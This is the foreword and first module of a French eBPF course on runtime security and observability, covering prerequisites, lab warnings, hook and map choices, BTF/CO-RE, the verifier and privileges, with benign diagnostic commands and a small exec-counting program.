# Avant-propos — Sécurité runtime & observabilité eBPF en pratique

Ce cours s'adresse aux **DevOps, DevSecOps, SRE, platform engineers et équipes de sécurité** qui doivent comprendre et exploiter eBPF en production, avec le niveau d'exigence d'un hedge fund : latence maîtrisée, preuve d'audit, détection fiable, réponse graduée et aucun angle mort sur les charges de trading. Il ne se limite pas à lancer quelques one-liners `bpftrace` : il montre comment lire le noyau, choisir un hook, écrire une règle, mesurer son coût, réduire les faux positifs et décider ce qui doit alerter, ce qui doit bloquer et ce qui doit être corrélé plus tard.

Le fil rouge tient en une phrase : **eBPF transforme le noyau en capteur programmable ; encore faut-il choisir le bon hook, filtrer au plus près de l'événement, prouver la détection et maîtriser le coût**. Chaque module relie un mécanisme du noyau à une décision d'exploitation et à une preuve que l'on peut présenter en revue de risque ou en incident.

## Objectifs pédagogiques

À l'issue du cours, vous saurez :

1. Expliquer le modèle eBPF : chargement, vérificateur, JIT, maps, ring buffer, BTF et CO-RE, hooks et privilèges.
2. Choisir un hook adapté (tracepoint, kprobe, uprobe, LSM, cgroup, XDP/tc) et justifier son compromis entre stabilité, précision et coût.
3. Construire une observabilité runtime légère : latence, appels système et flux réseau, avec corrélation par PID, cgroup, conteneur et préfixe d'identifiant.
4. Déployer Falco avec le probe eBPF moderne, écrire des règles, macros, listes et exceptions, puis intégrer les alertes sans confondre détection et blocage.
5. Déployer Tetragon, écrire des `TracingPolicy`, observer et appliquer des actions (`Post`, `Sigkill`, `Signal`, `Override`) sur un processus de test.
6. Mesurer le coût d'une instrumentation, détecter les événements perdus et défendre un budget de performance devant les équipes de trading.
7. Concevoir une chaîne de détection et de réponse : règles versionnées, tests négatifs, exceptions étroites, journaux corrélés et procédure d'incident.
8. Réussir l'examen final et les six travaux pratiques dans un environnement de laboratoire reproductible.

## Public et prérequis

**Public** : ingénieurs DevOps et plateforme, DevSecOps, SRE, analystes SOC, architectes sécurité et ingénieurs Linux qui exploitent déjà Kubernetes ou des serveurs de production. Le cours est rédigé pour des profils **senior** : on attend de la familiarité avec la ligne de commande, les processus, les signaux, les conteneurs et les bases de Kubernetes.

**Prérequis** :

- Linux avancé : processus, `fork`/`execve`, descripteurs de fichiers, signaux, cgroups v2, namespaces, permissions.
- Réseau : TCP/IP, DNS, TLS, notion de socket et de flux.
- Conteneurs et Kubernetes : images, pods, `kubectl exec`, DaemonSet, pods privilégiés, journaux de conteneurs.
- Outils : `bash`, `git`, `jq`, lecture du YAML et du C minimal. Aucune expérience préalable de `bpftrace`, Falco ou Tetragon n'est nécessaire.
- Pour les TP : un noyau Linux récent (idéalement 5.15 ou plus, BTF activé), un accès `root` ou des capacités adaptées dans une machine de laboratoire, 8 Go de RAM, 20 Go de disque libre et `kind`/`helm` pour les modules 3 et 4.

**Durée indicative** : 32 à 40 heures de contenu structuré, TP compris, plus un examen blanc. Le rythme conseillé est d'un module par demi-journée, avec le TP dans la même session ; les tests négatifs font partie de l'apprentissage et ne doivent pas être sautés.

## Avertissement lab : noyau, privilèges et données

> **Avertissement — laboratoire uniquement**
> Ce cours charge des programmes dans le noyau, attache des sondes à chaud et, pour Tetragon, peut tuer des processus. Travaillez dans une **VM jetable ou un cluster kind dédié**, jamais sur un poste de travail partagé, un serveur de production ou une machine de trading. Un programme eBPF défectueux ou un verifier trop permissif reste du code noyau : un crash ou un blocage est possible.

Cinq risques doivent être compris avant de commencer :

- **Privilèges noyau** : charger un programme eBPF demande `CAP_BPF` et souvent `CAP_PERFMON`, `CAP_NET_ADMIN` ou `CAP_SYS_ADMIN` selon le hook. Un conteneur privilégié qui charge des programmes eBPF peut observer ou modifier le comportement du noyau hôte ; ne l'exposez jamais à un utilisateur non fiable.
- **Portée hôte** : les programmes eBPF ne sont pas « limités au conteneur » par magie. Les hooks de traçage voient tous les processus de l'hôte, y compris hors de votre pod ; le filtrage cgroup ou PID est une décision explicite, pas une garantie du runtime.
- **Bases de données d'événements** : les événements peuvent contenir des chemins de fichiers, des lignes de commande, des adresses IP, des noms d'utilisateurs ou des extraits de contenu. Traitez les journaux d'audit runtime comme des données sensibles : rétention courte, accès restreint, pas de copie dans un dépôt Git.
- **Coût et bruit** : une sonde sur un appel système très fréquent (`openat`, `read`, `write`, `sys_enter`) peut dominer le CPU d'un serveur de trading et noyer les journaux. Mesurez avant de généraliser ; ne poussez jamais une règle en production sans test de charge.
- **Nettoyage** : ne supprimez jamais un programme eBPF que vous n'avez pas chargé (`bpftool prog list` peut afficher ceux de Cilium, kube-proxy, Falco ou Tetragon). Arrêtez vos propres outils (`Ctrl-C`, `helm uninstall`, `kind delete cluster`) et vérifiez que vos sondes ont disparu.

Vérifiez les outils et le noyau avant le premier TP :

```bash
uname -r
test -r /sys/kernel/btf/vmlinux && echo "BTF OK" || echo "BTF absent"
cat /proc/sys/kernel/unprivileged_bpf_disabled
command -v bpftool bpftrace kubectl kind helm jq gcc
```

Si `BTF absent`, utilisez une VM avec un noyau distribué récent (Debian/Ubuntu récent, Fedora, ou kernel `linux-image-generic` avec `CONFIG_DEBUG_INFO_BTF=y`) ; les modules 3 et 4 supposent BTF pour les probes eBPF modernes.

## Parcours des 8 modules et 6 TP

| Module | Contenu | Travail pratique |
|---|---|---|
| **1 — Fondations eBPF pour la sécurité et l'observabilité** | Modèle kernel/user, hooks, maps, BTF/CO-RE, vérificateur, privilèges et limites | **TP 1** : BTF, `bpftool`, `bpftrace` sur `execve`/`openat`, mesure de coût, nettoyage |
| **2 — Observabilité runtime sans agent lourd** | Événements noyau, métriques/logs/traces, `bpftrace`/BCC, Hubble/Cilium, overhead, choix des hooks, corrélation | **TP 2** : latence, appels système et flux réseau, preuve par comptage et comparaison de coût |
| **3 — Détection comportementale avec Falco** | Architecture, driver eBPF moderne et ring buffer, règles/macros/listes, priorités, exceptions, tuning, alertes | **TP 3** : Falco sur kind/local, shell dans un conteneur, règle personnalisée, exception légitime, preuve de non-blocage |
| **4 — Tetragon : traçage, politiques et enforcement** | Architecture, `TracingPolicy`, kprobes/LSM, événements, actions, conscience Kubernetes, limites et coût | **TP 4** : politiques exec/fichier/réseau, observation, enforcement sur un processus de test, nettoyage |
| **5 — Cilium, Hubble et sécurité réseau runtime** | Datapath eBPF, politiques L3-L7, visibilité Hubble, DNS, flux, refus et preuves réseau | **TP 5** : observation Hubble, politique réseau, test positif/négatif |
| **6 — Forensique et réponse à incident runtime** | Capture ciblée, chaîne de preuve, corrélation PID/cgroup/k8s, confinement, reconstruction de timeline | **TP 6** : scénario d'intrusion conteneur, collecte, corrélation et compte rendu |
| **7 — Industrialisation, performance et conformité** | Règles versionnées, CI, tests, gestion des exceptions, budget de performance, rétention, DORA/NIS2 | Atelier : revue de règles et budget de coût (pas de TP supplémentaire) |
| **8 — Projet final : plateforme runtime eBPF** | Architecture de détection et d'observabilité, séparation détection/action, exploitation, incident, feuille de route | **Projet final** : conception et preuves (pas de TP supplémentaire) |

**Répartition des TP** : TP 1 au module 1, TP 2 au module 2, TP 3 au module 3, TP 4 au module 4, TP 5 au module 5 et TP 6 au module 6. Les modules 5 à 8 étendent ce socle à Cilium/Hubble, à la détection transverse, à la performance et au projet final. Les corrigés détaillés, l'examen et les annexes se trouvent en fin de parcours.

## Comment lire ce cours

Chaque module commence par `N.0 Comprendre les concepts` avec un encadré `> **Prérequis et vocabulaire**`, un tableau Terme / Définition précise / Piège ou confusion, une analogie et l'enjeu hedge fund. Les sections suivantes détaillent les mécanismes avec des schémas, des tableaux et des blocs « Lecture pas à pas » qui expliquent chaque option d'une commande, d'un YAML ou d'un programme C, la sortie attendue et le piège associé. Les encadrés `> **En production / hedge fund**`, `> **Erreur de débutant**` et `> **À savoir expliquer**` signalent les points qui reviennent en revue et en entretien. Chaque module se termine par un quiz de cinq questions avec réponses argumentées repliées.

> **À savoir expliquer**
> « Pourquoi eBPF est-il plus adapté qu'un agent qui s'attache en `ptrace` à chaque processus ? » Parce que le programme eBPF s'exécute dans le noyau, au point d'événement, sans arrêter le processus cible ; le filtrage et l'agrégation se font avant le passage vers l'espace utilisateur, et un même agent couvre processus, fichiers, réseau et appels système. Le coût n'est pas nul pour autant : il dépend du hook, de la fréquence et de ce que l'on décide de remonter.

> **En production / hedge fund**
> Un hedge fund ne peut pas accepter un agent de sécurité qui ajoute une variance incontrôlée au chemin critique d'un moteur de trading. La question n'est pas « eBPF est-il rapide ? » mais « quel est le surcoût mesuré sur notre charge, à quelle fréquence, avec quelle perte d'événements, et quelle preuve gardons-nous ? ». Ce cours vous entraîne à répondre avec des chiffres et des tests négatifs, pas avec des affirmations.

## Sources de référence

Les sources ci-dessous sont les références à privilégier ; les versions et les noms d'options évoluent, vérifiez la documentation de la version installée dans votre environnement.

- eBPF — site de référence et cartographie de l'écosystème : https://ebpf.io/ ; livre *BPF Performance Tools* (Brendan Gregg) pour les outils d'observabilité.
- Documentation du noyau Linux — BPF : https://docs.kernel.org/bpf/ ; `bpf(2)` : https://man7.org/linux/man-pages/man2/bpf.2.html ; verifier : https://docs.kernel.org/bpf/verifier.html ; BTF : https://docs.kernel.org/bpf/btf.html ; CO-RE : https://docs.kernel.org/bpf/libbpf/ ; BPF LSM : https://docs.kernel.org/bpf/prog_lsm.html.
- Guide de référence BPF et XDP (Cilium) : https://docs.cilium.io/en/stable/reference-guides/bpf/ ; `bpftool` : https://github.com/libbpf/bpftool ; libbpf : https://libbpf.readthedocs.io/.
- `bpftrace` — référence du langage et des probes : https://bpftrace.org/docs/ ; dépôt : https://github.com/bpftrace/bpftrace.
- BCC — outils et tutoriels : https://github.com/iovisor/bcc ; liste des outils : https://github.com/iovisor/bcc/blob/master/docs/tools.md.
- Falco — documentation : https://falco.org/docs/ ; drivers et probe eBPF moderne : https://falco.org/docs/concepts/event-sources/kernel/ ; règles : https://falco.org/docs/concepts/rules/ ; exceptions : https://falco.org/docs/concepts/rules/exceptions/ ; chart Helm : https://github.com/falcosecurity/charts/tree/master/charts/falco ; Falcosidekick : https://github.com/falcosecurity/falcosidekick ; Falco Talon : https://github.com/falcosecurity/falco-talon.
- Tetragon — documentation : https://tetragon.io/docs/ ; `TracingPolicy` : https://tetragon.io/docs/concepts/tracing-policy/ ; sélecteurs et actions : https://tetragon.io/docs/concepts/tracing-policy/selectors/ ; enforcement : https://tetragon.io/docs/concepts/enforcement/ ; exemples : https://github.com/cilium/tetragon/tree/main/examples/tracingpolicy.
- Cilium et Hubble — documentation : https://docs.cilium.io/ ; Hubble : https://docs.cilium.io/en/stable/observability/hubble/.
- Kubernetes — sécurité des pods et runtime : https://kubernetes.io/docs/concepts/security/ ; Pod Security Standards : https://kubernetes.io/docs/concepts/security/pod-security-standards/.
- MITRE ATT&CK — conteneurs : https://attack.mitre.org/matrices/enterprise/containers/ ; NIST SP 800-61 (réponse à incident) : https://csrc.nist.gov/pubs/sp/800/61/r3/final ; NIST SP 800-190 (sécurité des conteneurs) : https://csrc.nist.gov/pubs/sp/800/190/final.
- DORA — règlement (UE) 2022/2554 : https://www.eiopa.europa.eu/digital-operational-resilience-act-dora_en ; NIS2 — directive (UE) 2022/2555 : https://digital-strategy.ec.europa.eu/en/policies/nis2-directive.

# Module 1 — Fondations eBPF pour la sécurité et l'observabilité

## 1.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Vous devez connaître les appels système Linux (`openat`, `execve`, `read`, `write`, `connect`), la différence entre espace utilisateur et espace noyau, les notions de processus, PID, descripteur de fichier et cgroup, ainsi que la ligne de commande `bash`. Une base de C aide à lire les signatures de hooks, sans être indispensable pour les TP. Vérifiez aussi que votre noyau expose BTF (`/sys/kernel/btf/vmlinux`) et que vous disposez des privilèges nécessaires dans une machine de laboratoire.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **eBPF** | Ensemble de programmes 64 bits chargés dans le noyau, vérifiés avant exécution puis éventuellement JIT-compilés, attachés à un hook et capables de lire des données, d'écrire dans des maps ou d'agir sur un paquet ou un processus. | Ce n'est pas un langage ni un module noyau : c'est un modèle d'exécution contraint, avec des helpers et des types de programmes limités. |
| **Hook** | Point d'insertion du noyau ou de l'espace utilisateur où le programme eBPF s'exécute : tracepoint, kprobe, uprobe, LSM, cgroup, XDP, tc, etc. | Un hook `kprobe` sur un appel système n'est pas un « syscall officiel » : le nom du symbole peut changer selon l'architecture et la version du noyau. |
| **Map** | Structure de données partagée entre le noyau et l'espace utilisateur, et entre programmes eBPF : hash, array, per-CPU, ring buffer, etc. | Les maps disparaissent avec le dernier descripteur qui les référence, sauf si elles sont épinglées dans `bpffs` (`/sys/fs/bpf`). |
| **Verifier** | Analyse statique du noyau qui rejette un programme non sûr : accès mémoire non bornés, boucles non bornées, appels interdits, pointeurs invalides. | Le verifier garantit la sûreté mémoire du programme, pas la justesse de votre règle de détection ni l'absence de coût excessif. |
| **JIT** | Compilation du bytecode eBPF en code machine natif exécuté dans le noyau. | Le JIT n'accélère pas magiquement un hook très fréquent ni les copies vers l'espace utilisateur ; mesurer reste obligatoire. |
| **BTF** | *BPF Type Format* : description compacte des types du noyau, exposée sous `/sys/kernel/btf/vmlinux` quand le noyau est compilé avec `CONFIG_DEBUG_INFO_BTF`. | BTF n'est pas du debug DWARF complet ni un symbole utilisateur : sans BTF, CO-RE et certains probes modernes ne fonctionnent pas. |
| **CO-RE** | *Compile Once, Run Everywhere* : compilation d'un programme avec des relocations de types, résolues au chargement par libbpf à partir du BTF de la machine cible. | CO-RE réduit les dépendances aux en-têtes du noyau, mais ne rend pas un kprobe sur une fonction privée stable entre versions. |
| **Tracepoint** | Point de trace déclaré par le noyau, avec un format stable exposé dans tracefs. | Plus stable qu'un kprobe, mais moins riche : on ne voit que les champs exposés par le tracepoint. |
| **Kprobe / kretprobe** | Sonde dynamique sur l'entrée ou le retour d'une fonction noyau, identifiée par son symbole. | Un kprobe peut viser une fonction inlinée ou absente, et son ABI n'est pas stable ; le coût peut être plus élevé qu'un tracepoint. |
| **Uprobe / uretprobe** | Sonde sur une fonction d'espace utilisateur, dans un binaire ou une bibliothèque partagée. | Il faut le bon binaire, le bon symbole ou offset, et souvent les symboles non supprimés ; les runtimes JIT (JVM, Node, V8) demandent des offsets ou des symboles spécifiques. |
| **LSM** | *Linux Security Module* : hooks de contrôle d'accès du noyau, attachables en eBPF si `CONFIG_BPF_LSM` et le paramètre de démarrage `lsm=...,bpf` sont actifs. | BPF LSM n'existe que sur les noyaux récents et configurations adaptées ; tous les hooks LSM ne sont pas forcément en `fmod_ret`. |
| **Ring buffer** | File circulaire partagée (`BPF_MAP_TYPE_RINGBUF`, noyau 5.8+) où les programmes poussent des événements et qu'un agent consomme via `mmap`. | Contrairement au buffer perf par CPU, il n'y a pas de copie par CPU, mais il n'est pas infini : des événements peuvent être perdus si le consommateur est trop lent. |
| **Cgroup** | Groupe hiérarchique de processus (cgroup v2 pour la plupart des hooks eBPF modernes) permettant de rattacher des programmes à un conteneur ou un service. | Le filtrage cgroup s'applique aux hooks cgroup ; un kprobe classique voit tout l'hôte, c'est à votre programme de filtrer par cgroup. |

**Analogie.** Imaginez une usine dont le noyau est le bâtiment central. Un agent qui utilise `ptrace` ou `strace` arrête chaque ouvrier à l'entrée pour l'interroger : précis mais coûteux. eBPF installe des **capteurs et des automates programmables** directement dans les murs : à chaque ouverture de porte (`openat`), chaque embauche (`execve`) ou chaque appel téléphonique (`connect`), le capteur applique un filtre, compte, agrège ou déclenche une alarme, sans arrêter la chaîne. Le **verifier** est le contrôle qualité qui refuse l'automate avant son installation ; les **maps** sont les panneaux d'affichage partagés entre l'atelier et la salle de contrôle ; **BTF/CO-RE** est le plan standardisé qui permet d'installer le même capteur sur des bâtiments de versions différentes.

**Enjeu hedge fund.** Sur une plateforme de trading, le budget de latence se compte souvent en microsecondes sur le chemin critique et en pourcentage de CPU sur les serveurs de marché. Un agent de sécurité qui ajoute 5 % de CPU ou une variance de 100 µs sur `openat` n'est pas acceptable sans mesure ni encadrement. eBPF permet de surveiller les exécutions de processus, les accès aux fichiers sensibles et les flux réseau avec un coût potentiellement très faible, à condition de choisir le hook, de filtrer côté noyau et de prouver le surcoût par une campagne de mesure reproductible.

## 1.1 Pourquoi eBPF pour la sécurité et l'observabilité

Les outils historiques ont chacun un angle mort :

| Approche | Ce qu'elle voit | Coût / limite | Usage typique |
|---|---|---|---|
| `auditd` / règles d'audit | Appels système sélectionnés, authentification | Configuration rigide, volume de logs, pas d'agrégation fine dans le noyau | Conformité, audit d'accès |
| `strace` / `ptrace` | Tous les appels système d'un processus précis | Arrêt/resume à chaque syscall, surcoût élevé, ciblage d'un PID | Débogage local |
| `perf` | Échantillonnage CPU, tracepoints, compteurs | Excellent pour le profilage, moins pour la détection comportementale et les décisions | Profilage de performance |
| Module noyau dédié | Tout, avec accès complet au noyau | Développement dangereux, compatibilité ABI, chargement de module privilégié | Instrumentation lourde, spécifique |
| **eBPF** | Processus, fichiers, réseau, ordonnanceur, sécurité | Verifier, privilèges, stabilité des hooks, coût à mesurer | Observabilité, détection, filtrage, enforcement ciblé |

eBPF apporte quatre propriétés utiles en production :

1. **Filtrage et agrégation dans le noyau** : on ne remonte que les événements utiles, ou un compteur/histogramme, au lieu de copier chaque appel système vers l'espace utilisateur.
2. **Un seul mécanisme pour plusieurs signaux** : exécution de processus, ouverture de fichiers, connexions réseau, latence d'ordonnancement, décisions LSM.
3. **Pas d'arrêt du processus cible** : contrairement à `ptrace`, le programme s'exécute dans le contexte du hook ; il peut néanmoins ralentir ce contexte, d'où la mesure.
4. **Capacité d'action** : selon le hook et le type de programme, eBPF peut refuser un paquet (XDP/tc), refuser une opération LSM ou tuer un processus (Tetragon via `Sigkill`/`Signal`), ce qui permet une réponse graduée.

> **En production / hedge fund**
> Un socle eBPF bien conçu remplace plusieurs agents lourds et fournit une vue homogène : qui exécute quoi, quel fichier est ouvert, quelle connexion sort, avec quel conteneur et quel pod. Mais il ne remplace ni la gestion des identités, ni les journaux applicatifs, ni la politique réseau : il les complète et fournit la preuve d'exécution runtime.

## 1.2 Architecture noyau / espace utilisateur

Un programme eBPF n'est pas un fichier exécutable lancé par le shell. Il est chargé par un **agent en espace utilisateur** (bpftool, bpftrace, BCC, libbpf, Falco, Tetragon), vérifié par le noyau, attaché à un hook, puis exécuté dans le contexte du noyau. Les résultats passent par des maps ou un ring buffer vers l'agent.

```text
  Espace utilisateur                          Noyau Linux
  +--------------------+       bpf(BPF_PROG_LOAD)      +----------------------+
  | Agent / loader     | ----------------------------> | Verifier             |
  | bpftrace, Falco,   |                               |  - bornes mémoire    |
  | Tetragon, libbpf   | <---- fd / bpf_link --------- |  - boucles bornées   |
  |                    |                               |  - helpers autorisés |
  |                    |                               +----------+-----------+
  |                    |                                          | JIT
  |                    |                                          v
  |                    |       bpf(BPF_MAP_CREATE)      +----------------------+
  |                    | ----------------------------> | Programme eBPF       |
  |                    |                               | attaché au hook      |
  |                    |                               +----+------------+----+
  |                    |                                    |            |
  |                    |          maps (hash, array)         |            | ringbuf
  |                    | <-----------------------------------+            |
  |                    | <------------------------------------------------+
  +--------------------+          événements / métriques / alertes
```

**Lecture pas à pas de l'exemple C minimal** (illustratif, pas compilé dans le TP) :

```c
#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

struct {
    __uint(type, BPF_MAP_TYPE_ARRAY);
    __uint(max_entries, 1);
    __type(key, __u32);
    __type(value, __u64);
} exec_count SEC(".maps");

SEC("tracepoint/sched/sched_process_exec")
int count_exec(void *ctx) {
    __u32 key = 0;
    __u64 *val = bpf_map_lookup_elem(&exec_count, &key);
    if (val)
        __sync_fetch_and_add(val, 1);
    return 0;
}

char LICENSE[] SEC("license") = "GPL";
```

- `SEC(".maps")` déclare une map `ARRAY` d'une entrée, visible par l'agent via `bpftool map dump`.
- `SEC("tracepoint/sched/sched_process_exec")` indique le type de programme et le hook : ici le tracepoint noyau `sched_process_exec`, déclenché après un `execve` réussi.
- `bpf_map_lookup_elem` est un helper autorisé par le verifier ; le pointeur retourné peut être `NULL`, d'où le test obligatoire.
- `__sync_fetch_and_add` effectue un incrément atomique ; sur un compteur très chaud, préférez une map per-CPU pour éviter la contention entre cœurs.
- `return 0` est la valeur de retour du programme (pour un tracepoint, elle est ignorée) ; la licence GPL est requise pour certains helpers.

L'agent crée la map, charge le programme avec `bpf(BPF_PROG_LOAD)`, récupère un descripteur de programme, l'attache via `perf_event_open`, `bpf_link` ou tracefs, puis lit la map. Quand l'agent s'arrête, ses descripteurs sont fermés et le programme est détaché (sauf épingle ou référence persistante). C'est pourquoi `bpftrace` nettoie automatiquement ses sondes à l'arrêt.

## 1.3 Hooks : où brancher, avec quel compromis

Le choix du hook est la première décision d'ingénierie. Un même besoin peut être satisfait par plusieurs hooks, avec des différences de stabilité, de performance et de sémantique.

| Hook | Type de programme | Stabilité | Coût relatif | Usage typique | Piège |
|---|---|---|---|---|---|
| Tracepoint | `BPF_PROG_TYPE_TRACEPOINT` | Élevée (ABI tracefs) | Faible | `sched_process_exec`, `sys_enter_openat`, `sock:inet_sock_set_state` | Moins de champs que le contexte noyau complet |
| Raw tracepoint | `BPF_PROG_TYPE_RAW_TRACEPOINT` | Moyenne-élevée | Faible | Accès brut aux arguments | Format des arguments lié à la version du noyau |
| Kprobe / kretprobe | `BPF_PROG_TYPE_KPROBE` | Faible (symboles privés) | Moyen à élevé | Fonctions noyau sans tracepoint, ex. `security_file_permission`, `tcp_connect` | Fonction inlinée ou renommée, `kallsyms` restreint, coût |
| Fentry / fexit | `BPF_PROG_TYPE_TRACING` | Moyenne-élevée (BTF) | Faible | Remplacement moderne des kprobes sur noyaux 5.5+ | Nécessite BTF et CONFIG_BPF_EVENTS |
| Uprobe / uretprobe | `BPF_PROG_TYPE_KPROBE` | Faible (binaire) | Moyen | Fonctions applicatives, bibliothèques, JVM, Python | Symboles absents, binaires statiques, ASLR/offsets |
| LSM | `BPF_PROG_TYPE_LSM` | Moyenne (noyau/config) | Faible à moyen | Contrôle d'accès, refus d'ouverture/exécution | `CONFIG_BPF_LSM`, `lsm=bpf`, hooks compatibles |
| XDP | `BPF_PROG_TYPE_XDP` | Élevée (API) | Très faible (avant `skb`) | Filtrage DDoS, délestage, redirection précoce | Mode générique plus lent que native ; peu adapté à l'audit applicatif |
| TC / TCX | `BPF_PROG_TYPE_SCHED_CLS` | Élevée | Faible | Politique réseau, comptage, mirroring par interface | Nécessite `CAP_NET_ADMIN` ; périmètre par interface |
| Cgroup | Types `CGROUP_*` | Élevée | Faible | Filtrage de connexions/sockets, portée conteneur, `socket_create`, `connect` | cgroup v2 pour la plupart des hooks ; portée par hiérarchie |
| Perf event | `BPF_PROG_TYPE_PERF_EVENT` | Élevée | Moyen | Échantillonnage CPU, profils | Fréquence à régler, biais d'échantillonnage |

**Règle de choix** : commencez par le hook le plus **déclaratif et stable** qui répond à la question. Pour l'exécution de processus, `sched_process_exec` ou `sched_process_exit` (tracepoints) suffisent souvent ; pour une ouverture de fichier, les tracepoints `sys_enter_openat`/`sys_exit_openat` sont stables, mais un LSM `file_open` voit la décision de sécurité et le contexte `struct file`. Pour un flux réseau, `tcp_connect`/`tcp_close` (kprobes) ou les tracepoints `sock` donnent les adresses, tandis que XDP/tc voient les paquets. Pour une décision de blocage, seul un hook qui autorise le contrôle (LSM, XDP/tc, override de kprobe) le permet.

> **Erreur de débutant**
> « Je mets un kprobe sur `vfs_read` pour tout surveiller. » Sur un serveur qui lit des centaines de milliers de fichiers par seconde, ce kprobe s'exécute pour chaque lecture, y compris les lectures de bibliothèques et de caches ; le surcoût et le volume d'événements explosent. Préférez un tracepoint ciblé, un filtre cgroup/PID, ou un hook LSM sur les ouvertures sensibles.

## 1.4 Maps et communication noyau → utilisateur

Les maps sont le seul état persistant d'un programme eBPF. Les plus courantes :

| Type de map | Rôle | Points d'attention |
|---|---|---|
| `BPF_MAP_TYPE_ARRAY` | Tableau à index fixe, accès direct | Taille fixe, une seule entrée par clé ; contention si partagée sur hot path |
| `BPF_MAP_TYPE_HASH` | Table clé/valeur dynamique | Coût des hachages, capacité à dimensionner, pas d'ordre |
| `BPF_MAP_TYPE_PERCPU_ARRAY` / `PERCPU_HASH` | Une copie par CPU | Élimine la contention en écriture ; l'agent doit agréger les CPU |
| `BPF_MAP_TYPE_LRU_HASH` | Hash à éviction LRU | Utile pour suivre des flux/sockets ; peut perdre des entrées anciennes |
| `BPF_MAP_TYPE_RINGBUF` | File d'événements partagée multi-producteurs | Taille en puissance de 2, consommateur `mmap`, perte si trop lent |
| `BPF_MAP_TYPE_PERF_EVENT_ARRAY` | Buffer perf par CPU | Plus ancien, copies par CPU, réveils plus nombreux ; remplacé par ringbuf quand possible |
| `BPF_MAP_TYPE_PROG_ARRAY` | Table de programmes pour tail calls | Chaînage de programmes, limite de profondeur |
| `BPF_MAP_TYPE_ARRAY_OF_MAPS` / `HASH_OF_MAPS` | Maps imbriquées | Gestion de configuration par conteneur/cgroup |

Pour les événements à haut débit, `RINGBUF` est le choix par défaut sur les noyaux récents : un seul buffer partagé, moins de copies, consommation ordonnée. Pour les métriques, les maps per-CPU + agrégation utilisateur sont souvent plus économiques qu'un événement par occurrence. Pour les traces, le ring buffer reste le bon outil, mais l'agent doit suivre son rythme : si le producteur va plus vite que le consommateur, des événements sont perdus (compteur de pertes à surveiller).

## 1.5 BTF et CO-RE : portabilité des programmes

Un programme eBPF qui lit un champ d'une structure noyau (`task_struct->cred`, `sock->__sk_common.skc_daddr`) doit connaître l'offset de ce champ sur la machine cible. Sans BTF, il faut compiler contre les en-têtes exacts du noyau, ce qui casse à chaque version ou distribution. Avec BTF et CO-RE :

1. `bpftool btf dump file /sys/kernel/btf/vmlinux format c` génère un en-tête `vmlinux.h` portable décrivant les types du noyau.
2. Le programme est compilé avec `preserve_access_index` (ou l'option CO-RE de libbpf) : les accès aux champs deviennent des relocations.
3. Au chargement sur la machine cible, libbpf lit son BTF (`/sys/kernel/btf/vmlinux`), résout les offsets réels et adapte le programme.
4. Si un champ a disparu ou changé de type, le chargement échoue proprement avec un message du type « CO-RE relocation failed » ; il faut alors adapter le programme.

```bash
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format c | head -20
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format raw | grep -m1 "STRUCT 'task_struct'"
```

- `format c` produit le `vmlinux.h` lisible par le compilateur C ; ne l'ajoutez pas à Git, régénérez-le pour votre noyau de build.
- `format raw` permet de vérifier qu'un type existe et d'inspecter sa définition.
- BTF ne remplace pas la stabilité des hooks : un kprobe sur une fonction supprimée entre versions échouera même avec CO-RE. Les tracepoints, fentry/fexit et LSM sont préférables pour la portabilité.

> **À savoir expliquer**
> « Pourquoi CO-RE ne me dispense-t-il pas de tester sur le noyau cible ? » Parce que CO-RE adapte les **offsets de types** présents dans le BTF, pas la sémantique des hooks, la disponibilité des fonctions, les helpers autorisés selon le type de programme, ni les champs supprimés. Un programme qui compile sur 6.1 peut échouer à se charger sur 5.15 si un champ ou un hook n'existe pas ; il faut un test de chargement dans la CI ou au déploiement.

## 1.6 Verifier, privilèges et limites

Le verifier est un analyseur statique exécuté au chargement. Il parcourt tous les chemins possibles du programme et vérifie notamment :

- **Bornes mémoire** : tout accès à une map, à la pile ou à une structure noyau doit être prouvé dans les limites, ou via un helper `bpf_probe_read_kernel` qui gère la faute.
- **Pile limitée à 512 octets** par programme ; les grosses structures doivent vivre dans des maps ou être lues champ par champ.
- **Boucles bornées** : depuis le noyau 5.3, les boucles sont autorisées si le verifier peut prouver une borne ; avant, il fallait dérouler le code.
- **Appels autorisés** : pas d'appel arbitraire à une fonction noyau ; uniquement des helpers et des fonctions BPF à fonctions BPF (`BPF-to-BPF`) dans les limites permises.
- **Complexité** : limite de traitement de l'ordre du million d'instructions vérifiées ; un programme trop gros ou trop ramifié est rejeté avec un journal détaillé.
- **Pointeurs** : le verifier suit la provenance des pointeurs (map, pile, contexte, paquet) et interdit les conversions douteuses ou les fuites de pointeur noyau vers l'utilisateur.
- **Pas de flottants** dans les programmes classiques, pas de sommeil ni d'attente bloquante dans la plupart des types de programmes.

Les privilèges ont évolué :

| Capacité / réglage | Portée | Remarque |
|---|---|---|
| `CAP_BPF` | Chargement de programmes et création de maps (noyau 5.8+) | Souvent accompagné de `CAP_PERFMON` pour les probes et `CAP_NET_ADMIN` pour XDP/tc |
| `CAP_PERFMON` | Accès aux événements perf et à certaines sondes | Introduit pour séparer l'observabilité de `CAP_SYS_ADMIN` |
| `CAP_NET_ADMIN` | Attachement tc, XDP, certaines opérations réseau | Requis même avec `CAP_BPF` pour les hooks réseau |
| `CAP_SYS_ADMIN` | Ancien régime, nombreux cas résiduels | Sur les vieux noyaux, c'est la capacité fourre-tout |
| `/proc/sys/kernel/unprivileged_bpf_disabled` | Autorise/interdit eBPF aux utilisateurs non privilégiés | `0` = autorisé, `1` = interdit, `2` = interdit définitivement jusqu'au reboot. La plupart des distributions récentes le mettent à `2` |
| `BPF token` (noyau 6.9+) | Délégation contrôlée de chargement dans un conteneur | À utiliser avec un démon privilégié, pas comme substitut à une politique de privilèges |

Les bugs du verifier ont historiquement permis des élévations de privilèges locales (par exemple CVE-2020-8835 ou CVE-2021-3490) lorsque eBPF non privilégié était activé. D'où la règle : **désactiver eBPF non privilégié** et traiter tout conteneur capable de charger des programmes comme un composant de confiance de l'hôte.

Limites à connaître avant de promettre monts et merveilles :

- **Pas de garantie de stabilité des kprobes** : le nom du symbole et la signature peuvent changer ; `kallsyms` peut être restreint, et certains symboles sont inlinés.
- **Perte d'événements** : ring buffer plein, CPU saturé, agent bloqué. Surveillez les compteurs de pertes et testez à charge.
- **Coût non nul** : chaque hook ajoute des instructions sur le chemin chaud ; un `printf` par événement ou un filtre trop large coûte cher.
